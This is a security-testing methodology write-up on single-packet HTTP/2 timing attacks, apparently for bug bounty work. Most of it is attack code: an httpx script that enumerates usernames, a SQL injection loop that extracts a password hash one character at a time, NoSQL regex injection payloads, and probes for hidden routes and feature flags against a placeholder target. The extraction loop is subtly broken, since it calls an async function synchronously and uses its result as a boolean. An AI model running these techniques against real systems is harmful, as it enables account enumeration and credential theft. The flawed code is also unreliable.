# Single-Packet Timing Attack: Reliable Sub-Millisecond Remote Timing Oracles

**Severity:** P2–P3 (username enumeration = P3; secret/config extraction = P2)

## Overview

Web timing attacks exploit response time differences to infer secrets. Network jitter (1–100ms) historically made these impractical for sub-ms signals. Single-packet technique: bundle multiple HTTP requests into one TCP packet (HTTP/2 or HTTP pipelining) → all arrive at server simultaneously → server processes from local memory → jitter affects every request equally → relative timing measurable from same baseline → reliable sub-1ms differentials.

## Indicators of Vulnerability

- Endpoint performs variable-cost operations based on input (bcrypt only for valid usernames; DB lookup only for existing records)
- Endpoint returns same HTTP status/body regardless of secret state (timing = only signal)
- No artificial response-time jitter added
- Sensitive operations not constant-time

## Exploitation Methodology

### Phase 1: Detect Timing Oracle

1. ID operation with two outcomes (valid/invalid, exists/not, authorized/unauthorized)
2. Send 10 requests per case in single TCP packet
3. Measure average response time per case
4. Difference ≥ ~0.5ms consistently = oracle confirmed

### Phase 2: Statistical Validation (Welch's t-test)

```python
from scipy import stats

valid_times   = [1.2, 1.3, 1.1, 1.4, 1.2]  # e.g., existing username
invalid_times = [0.3, 0.2, 0.3, 0.25, 0.3] # e.g., non-existent username

t_stat, p_value = stats.ttest_ind(valid_times, invalid_times)
if p_value < 0.01:
    print("Timing oracle confirmed with high confidence")
```

p < 0.01 = difference extremely unlikely to be noise.

### Phase 3: Caido Automate (concurrent mode)

Holds all queued requests; flushes together for near-simultaneous delivery.

### Phase 4: Custom Python with httpx (HTTP/2)

```python
import asyncio
import httpx
import time

async def timing_oracle(client, payload):
    start = time.perf_counter()
    await client.post(
        'https://target.example.com/api/login',
        json={'username': payload, 'password': 'invalid'}
    )
    return time.perf_counter() - start

async def enumerate_usernames(candidates):
    async with httpx.AsyncClient(http2=True) as client:
        tasks = [timing_oracle(client, u) for u in candidates]
        times = await asyncio.gather(*tasks)
    for username, elapsed in zip(candidates, times):
        print(f"{username}: {elapsed*1000:.2f}ms")
```

### Phase 5: Character-by-Character Secret Extraction

```python
# Binary search on character-by-character extraction via SQL timing oracle
password = ''
for pos in range(1, 33):  # 32-char MD5 hash
    for char in '0123456789abcdef':
        payload = f"admin' AND SUBSTRING(password,{pos},1)='{char}'--"
        if timing_oracle(payload):
            password += char
            break

print(f"Extracted hash: {password}")
```

## Example Requests and Responses

### Username Enumeration via Login Timing

```
POST /api/login HTTP/2
Host: target.example.com
Content-Type: application/json

{"username": "admin", "password": "wrongpassword"}
```

```
HTTP/2 401 Unauthorized
{"error": "Invalid credentials"}
# Response time: ~320ms (bcrypt comparison ran)
```

```
POST /api/login HTTP/2
Host: target.example.com
Content-Type: application/json

{"username": "xxxxxxxxxxx", "password": "wrongpassword"}
```

```
HTTP/2 401 Unauthorized
{"error": "Invalid credentials"}
# Response time: ~1ms (early exit, no hash comparison)
```

Same status + body — only timing distinguishes.

### Masked Configuration Discovery

```
POST /api/internal/feature?flag=dark_mode HTTP/2
Host: target.example.com

# Flag exists → DB lookup → 1.7ms
# Flag absent → immediate return → 0.3ms
# Both return: HTTP/2 200 OK {"status": "ok"}
```

### Hidden Route Discovery

```
# Routes that exist: auth check runs, returns 403
GET /admin HTTP/2          → 15ms
GET /config HTTP/2         → 12ms

# Routes that don't exist: immediate 404 from router
GET /xxxxxxxxxxx HTTP/2    → 1ms
GET /zzzzzzzzzzz HTTP/2    → 1ms
```

## Validation and Impact Demonstration

**What this enables:**
- **Username/account enumeration**: confirm identifier exists despite uniform error responses
- **Config and feature flag discovery**: map internal flags, A/B states, disabled endpoints
- **Blind injection confirmation**: confirm successful injection into uniform-response systems (NoSQL, GraphQL)
- **Secret extraction**: character-by-character via timing oracle

### NoSQL Injection Timing Oracle

```
# Valid filter — document found → 1.2ms
{"user": "admin"}

# Invalid filter — document not found → 0.3ms
{"user": "xxx"}

# Injected filter — timing reveals first char match
{"user": {"$regex": "^a"}}  → 1.2ms (matches)
{"user": {"$regex": "^b"}}  → 0.3ms (no match)
```

### t-test Interpretation

```
t-statistic: 18.4
p-value: 0.000003

→ p < 0.01: timing oracle confirmed → proceed to enumeration
```

## Key Takeaways

- Network jitter doesn't prevent timing attacks with single-packet delivery — all requests share same baseline.
- Sub-ms differences (0.3ms vs 1.2ms) reliably detectable.
- Uniform HTTP status/body doesn't prevent leakage if response times differ.
- Welch's t-test: rigorous statistical validation before full enumeration.
- Broadly applicable: login endpoints, feature flags, route discovery, blind injection, secret extraction.
- Mitigations: constant-time comparisons (`hmac.compare_digest`); artificial response-time jitter; rate limiting on bulk requests; HTTP/2 with stream-level isolation.
